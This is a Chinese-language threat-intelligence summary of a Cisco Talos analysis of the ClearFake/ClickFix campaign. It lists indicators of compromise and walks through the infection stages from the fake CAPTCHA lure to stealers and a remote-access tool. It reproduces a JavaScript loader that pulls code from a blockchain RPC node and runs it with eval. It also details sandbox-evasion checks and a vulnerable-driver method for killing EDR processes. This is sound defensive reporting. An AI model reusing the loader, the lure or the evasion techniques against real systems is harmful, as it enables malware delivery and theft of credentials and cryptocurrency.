# [事件] Cisco Talos拆解ClearFake跨平台ClickFix投递链（2026-09）：假Google验证码分流macOS终端curl与Zig窃密器

* **攻击类型**：ClearFake（EtherHiding 区块链脚本托管）+ ClickFix 跨平台假验证码社工诱骗（Windows WebDAV 命令行执行 + macOS Terminal `curl` 分流）投递 Amatera 窃密器、ZigCryptoStealer 剪贴板劫持木马、Go 反向代理与 NetSupport Manager 远控
* **活跃时间与地区**：2026 年 3 月 16 日部署 `ZigCryptoStealer` 链上 C2 合约（截至 7 月 26 日完成 39 次 `setData` 轮换）；2026 年 4 月在乌克兰某政府机构终端遥测中首现 `verification.google` WebDAV 执行（追踪为 `UAT-10820`，Talos 中等置信度研判属俄罗斯威胁行为者）；2026 年 6 月 30 日至 7 月 30 日观测到 6 个链上轮换 C2 域名活跃，其中 `static[.]quorashift[.]cc` 覆盖 38 个国家、`lb[.]propertyfind[.]cc` 覆盖 98 个国家（DNS 请求主要来自美国、印度尼西亚、巴西、印度与埃及）；2026 年 9 月 8 日 Cisco Talos 发布完整技术拆解报告
* **涉事软件与样本**：
  * **涉案恶意家族与伪装载体**：ClearFake 浏览器注入脚本、伪装 Google CAPTCHA 的 ClickFix 验证浮层、伪装 DLL 加载器 `pf.ch` 与 `verification.google`、**Amatera / ACR 窃密器**（含构建标签 `4.1.5-alpha` 与 `GETWELLV2`）、NativeAOT 恶意侧加载 DLL `Secur32.dll`（由合法 Chrome 组件 `platform_experience_helper.exe` 侧加载）、**ZigCryptoStealer**、签名内核驱动 `DCRCVDrv.sys`（`MOCOMSYS & DCRC` / `DCRCV_U Driver`，设备 `\Device\DCRCVDRV_U`）、Go 语言反向 TCP 代理（`github.com/acr/proxy-panel/cmd/bot` + Yamux）、**NetSupport Manager 12.44**（`hypersnap.exe` 实为重命名签名版 `client32.exe` + `PCICL32.DLL`，许可 `KAKAN` / 序列号 `NSM789508`）
  * **区块链智能合约与 RPC 节点**：
    * ClearFake 一阶段 BSC 测试网 RPC：`bsc-testnet-rpc[.]publicnode[.]com`、合约 `0x886d310Ac23e05EA705e24E513D19f53793832A9`
    * Windows 二阶段合约：`0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff`
    * macOS 二阶段合约：`0x68DcE15C1002a2689E19D33A3aE509DD1fEb11A5`
    * `ZigCryptoStealer` C2 合约（BSC 主网 RPC `bsc[.]rpc[.]blxrbdn[.]com`）：`0x7CC3cFC1Ac007B8c6566fD2C7419b15a75473468`
  * **WebDAV 分发域名、C2 与死信箱**：
    * WebDAV / macOS 分发域：`leaguejazire[.]com` 随机子域（`pf.ch`）、`riyazinikokar[.]xyz` 子域（macOS `curl` 命令分支）
    * Amatera 死信箱与主控 C2：`https[:]//telegra[.]ph/Functions-04-03`（解码为 `145.249.109[.]147:443`）、`45.150.34[.]2:443`（TLS SNI 与 HTTP Host 伪装 `github[.]com`）
    * `ZigCryptoStealer` 链上轮换 C2 域名：`fd[.]gstats-api-contact[.]cc`、`pkg[.]vogueatelier[.]cc`、`kffd3[.]vogueatelier[.]cc`、`kffd3[.]vexlatech[.]cc`、`static[.]quorashift[.]cc`、`lb[.]propertyfind[.]cc`
    * Go 代理 C2：`wss://"update[.]dubbedmuch[.]cc"/`
    * NetSupport 分支下载与网关：`https://kr[.]cedar2glanz[.]ru/jewel[.]js`、`https://phys[.]stunned-amniotic[.]com/hub[.]log`、网关 `paternal-angrily[.]com:443`（解析至俄罗斯 IP `212.118.56[.]166`）
  * **样本 SHA-256 哈希**：
    * Chrome 侧加载载荷压缩包（ZIP）：`279d04c0cfd700c8bcb9acbed528131d3ffef8e25d12713e8649772739aecb92`
    * Go 反向代理 Shellcode Blob：`643ef35536ff9273fb84b8504467b1a5645cd3ffd5476d64b99244b02131b205`
    * 解包后 Go 反向代理可执行文件：`1819827e17f31e72d456158b6b9c90af25a65945f6f05d04a060da9f24179b25`
    * NetSupport Manager 投递压缩包（`hub[.]log` ZIP）：`bd36f4c15fe0acb6748da5ed12e45dcc37d412385812c078d1e4f04730e9f69b`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：被黑网站 Cloudflare Worker 注入与区块链跨平台指纹分流

* **行为序列与强迫交互**：
  1. 受害者访问被植入恶意 Cloudflare Worker 的受损网站，Worker 向网页注入 ClearFake 初始 JavaScript 代码。
  2. 该脚本通过 `bsc-testnet-rpc[.]publicnode[.]com` 发起 JSON-RPC `eth_call` 请求，查询托管在 BNB Smart Chain（BSC）测试网上的智能合约 `0x886d310Ac23e05EA705e24E513D19f53793832A9`（EtherHiding 技术，将区块链充当抗封禁存储），对返回载荷进行 ABI 字符串解码与 Base64 解码后通过 `eval` 执行。
  3. 恶意脚本先执行 `!isHeadless() && !isLocalhost()` 反分析环境检测，随后依据访客操作系统指纹实施跨平台分流：
     * 若识别为 **Windows（`isWindows`）**，拉取并执行合约 `0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff` 中的浏览器阶段代码；
     * 若识别为 **macOS（`isMac`）**，拉取并执行合约 `0x68DcE15C1002a2689E19D33A3aE509DD1fEb11A5` 中的专属代码。
  4. 随后浏览器阶段为受害者生成唯一标识并写入 `cjs_id` Cookie，向追踪合约查询该标识是否已完成目标任务。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为静默指纹校验与链上脚本拉取）。

![阶段 1 实景（报告原图）：反混淆 ClearFake JavaScript 代码通过 BSC 测试网 RPC 调用智能合约并按 isWindows 与 isMac 分流执行](../../assets/report_screenshots/p1_perm/blog-talosintelligence-c-ea5100d12e_37d93ee1.png)

#### 阶段 2：假 Google CAPTCHA 浮层与跨平台 ClickFix 终端粘贴诱骗

* **行为序列与强迫交互**：
  1. 若终端未命中无头/本地分析环境且尚未完成感染，脚本在被黑页面上覆盖渲染一个高仿 **Google CAPTCHA** 风格的虚假人机验证复选框浮层。
  2. **Windows 分支诱导**：验证浮层向受害者展示操作步骤，要求打开 Windows“运行（Run）”对话框、粘贴已自动写入剪贴板的命令并按回车键执行。该剪贴板命令利用批处理延迟扩展在运行时动态拼出 `pushd`、`rundll32` 与 `popd`，通过 WebDAV UNC 路径访问 `leaguejazire[.]com` 随机子域并携带受害者标识目录，以 32 位 `rundll32.exe` 按导出序号 `#1` 执行伪装成非标准扩展名的 DLL `pf.ch`（与乌克兰政府机构终端观测到的 `verification.google,#1` 遵循完全相同的 WebDAV + `WebClient` 服务 + `rundll32` 序号执行模式）。
  3. **macOS 分支诱导**：macOS 浏览器阶段沿用完全相同的无头检测、受害者追踪及虚假人机验证界面设计，但向 Mac 用户下发专属指令，诱骗受害者打开 **Terminal（终端）** 并粘贴执行一条带有伪造 macOS User-Agent 字符串的 `curl` 命令，向 `riyazinikokar[.]xyz` 子域发起请求。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 针对 Windows 访客，页面覆盖的仿 Google CAPTCHA 验证框指示受害者打开 Windows“运行”对话框、粘贴剪贴板内容并按回车键（`"instructing the victim to open the Windows Run dialog, paste the clipboard contents, and press Enter"`）。
> * 针对 macOS 访客，同款仿验证界面指示受害者打开 Terminal 并粘贴运行一条附带 macOS User-Agent 的 `curl` 命令（`"instructs the victim to open Terminal and paste a command that uses curl with a macOS user-agent string"`）。

#### 阶段 3：内存解密加载 Amatera 窃密器与 C2 下发二次任务

* **行为序列与强迫交互**：
  1. 受害者执行 ClickFix 命令后，Windows 侧通过 WebDAV 启动隐蔽加载器：
     * `pf.ch` 分支利用向量化异常处理（VEH）、XOR/LZNT1 解码及 Windows Fibers 在内存中解码并反射加载 **Amatera / ACR 窃密器**（构建标签 `4.1.5-alpha`，含死信箱标识 `GETWELLV2`）；随后访问 `https[:]//telegra[.]ph/Functions-04-03` 伪装 Rust 教程页面提取 Base64 编码的 C2 地址 `145.249.109[.]147:443`。
     * `verification.google` 分支通过 `ntdll.dll` 未公开异步回调 `TpAllocWork` 与直接 WoW64 系统调用，在内存中映射并覆写合法 `dbghelp.dll` 代码节（DLL Hollowing / Module Stomping）以启动 Amatera，并直接解密硬编码主控 `45.150.34[.]2:443`（TLS SNI 伪装为 `github[.]com`）。
  2. 两支 Amatera 均请求 `GetEndpoints` 获取加密任务策略：其中 `verification.google` 分支规则涵盖逾 400 项浏览器、扩展、通讯工具（Telegram、Signal、WhatsApp）、逾 100 处桌面钱包及密码管理器/VPN/远控（KeePass、Bitwarden、1Password、RoboForm、NordPass、WinAuth、Authy、FileZilla、AnyDesk、NordVPN、AzireVPN）与 4 条文件抓取规则（桌面、下载、文档、最近项目中的 `.kdbx`、`.p12`、`.pfx`、`.pem` 等逾 100 种密钥与钱包文件模式）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 3 实景（报告原图）：pf.ch 与 verification.google 双分支并行 WebDAV 感染链与 Amatera 二次载荷任务全景图](../../assets/report_screenshots/p1_perm/blog-talosintelligence-c-ea5100d12e_17538454.png)

#### 阶段 4：DLL 侧加载、BYOVD 杀软瘫痪、ZigCryptoStealer 与远控收割

* **行为序列与强迫交互**：
  1. **分支一（`pf.ch` 二次载荷 1 — ZigCryptoStealer 与 BYOVD 关停 EDR）**：Amatera 解析 `ld` 任务数组后优先拉取 ZIP 包，释放合法 Google Chrome 签名组件 `platform_experience_helper.exe` 侧加载恶意 .NET NativeAOT DLL `Secur32.dll`；后者枚举并哈希比对安全软件进程名，通过未校验调用者权限的签名驱动 `DCRCVDrv.sys`（IOCTL `0x2205c0` 调用 `ZwTerminateProcess`）在内核层强杀 EDR 进程，同时以挂起方式启动 `C:\Windows\explorer.exe` 并注入用 Zig 编写的 **ZigCryptoStealer**——持续轮询系统剪贴板、识别多种加密货币钱包地址并静默替换为攻击者地址，同时伪装 ERC-20 余额查询向 BSC 主网合约 `0x7CC3cFC1Ac007B8c6566fD2C7419b15a75473468` 发起 `eth_call` 动态拉取轮换 C2（如 `lb[.]propertyfind[.]cc`）。
  2. **分支一（`pf.ch` 二次载荷 2 — Go 反向 TCP 代理）**：通过无文件 x86 shellcode 内存解包 Go 二进制，读取 `MachineGuid` 与主机名后通过 `wss://"update[.]dubbedmuch[.]cc"/` 与 HashiCorp Yamux 复用隧道将受害机变为反向 TCP 代理节点。
  3. **分支二（`verification.google` 二次载荷 — NetSupport Manager 持久化远控）**：通过无文件 PowerShell 下载执行 `https://kr[.]cedar2glanz[.]ru/jewel[.]js`，完成 7 项硬件/时间/虚拟显卡反沙箱校验后，在后台并行请求 GitHub API、npm、Docker Hub、PyPI、NuGet 与 PowerShell Gallery 制造开发者诱饵流量掩护下载 `hub[.]log` ZIP 包，提取至 `%APPDATA%` 下基于 `MachineGuid|zdozwoqx3c` 哈希生成的目录，创建用户登录计划任务并无窗口启动重命名为 `hypersnap.exe` 的 NetSupport Manager 12.44 客户端，隐藏托盘与聊天/断连控件，每 60 秒轮询位于俄罗斯的 HTTP 网关 `paternal-angrily[.]com:443`（`212.118.56[.]166`），赋予操作员完整屏幕/输入控制、文件传输与远程 Shell 权限。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **1. ClearFake 区块链载荷与跨平台分流脚本**：
  * 一阶段通过 `fetch("hxxps://bsc-testnet-rpc[.]publicnode[.]com", ... method: "eth_call")` 读取 ABI 编码字符串，经 `decodeAbiString` 与 `eval(atob(value))` 执行，并在非无头且非本地调试环境下按 `isWindows` / `isMac` 拉取不同链上合约：

```javascript
async function loadContractStage(address) {
  const response = await fetch(
    "hxxps://bsc-testnet-rpc[.]publicnode[.]com",
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        jsonrpc: "2.0",
        id: 97,
        method: "eth_call",
        params: [{
          to: address,
          data: "0x6d4ce63c"
        }, "latest"]
      })
    }
  );
  const value = decodeAbiString((await response.json()).result);
  eval(atob(value));
}

if (!isHeadless() && !isLocalhost()) {
  if (isWindows) {
    loadContractStage("0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff");
  } else if (isMac) {
    loadContractStage("0x68DcE15C1002a2689E19D33A3aE509DD1fEb11A5");
  }
}
```

* **2. 伪装 WebDAV DLL 加载器与无文件模块覆写（Module Stomping）**：
  * `pf.ch` 仅公开导出函数 `moor`（序号 `#1`），导入表仅含 `AddVectoredExceptionHandler` 与 `__mb_cur_max`，依靠 VEH 异常处理与 `hit` 事件触发 Windows Fibers 执行 XOR + LZNT1 解码。
  * `verification.google` 导出函数 `CfgInspectModuleData`（序号 `#1`），通过 `ntdll.dll` 的 `TpAllocWork` 异步回调进入控制流平坦化解包循环，自建 WoW64 直接系统调用桩，映射干净的 `dbghelp.dll` 后覆写其代码段并恢复可执行属性执行。
* **3. Amatera 加密通信与二次任务协议**：
  * 死信箱 `telegra[.]ph/Functions-04-03` HTML 源码内藏 `r.]MTQ1LjI0OS4xMDkuMTQ3)0(` 标记（Base64 解码为 `145.249.109[.]147`）；随后通过 WoW64 门与 AFD Socket 直连 443 端口。
  * C2 配置采用 ECDH + ChaCha20-Poly1305 传输加密，内层再经 Base64 与密钥 `852149723\x00` XOR 解码得到 JSON；`ld` 数组通过 `u`（URL）、`tf`（载荷类型，如 `1` 为文件/压缩包、`4` 为 PowerShell）、`tr`（`1` 为落盘、`2` 为无文件 IEX/内存执行）与 `p`（优先级）调度二次任务。
* **4. BYOVD 驱动强杀 EDR 与 PowerShell 7 项反沙箱检查**：
  * NativeAOT `Secur32.dll` 校验安全进程名哈希后向 `\Device\DCRCVDRV_U` 发送 IOCTL `0x2205c0` 传入 4 字节 PID，驱动未经调用者鉴权直接 `ZwTerminateProcess`。
  * NetSupport 分支 PowerShell 执行前依次校验：C 盘卷序列号（匹配 `4E014A2F` 时跳过后续检查）、`LastBootUpTime` 运行时长 ≥ 10 分钟、`NtDelayExecution(500ms)` 与 `GetTickCount64` 差值 ≥ 400ms、处理器数、物理内存 ≥ 3.2 GiB、`Win32_VideoController.AdapterRAM` ≥ 384 MiB，以及显示适配器名称/厂商不得命中 36 个虚拟化特征字符串。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ClearFake WebDAV infection chain delivers Amatera stealer, ZigCryptoStealer, and NetSupport Manager - Cisco Talos](https://blog.talosintelligence.com/clearfake-webdav-infection-chain)
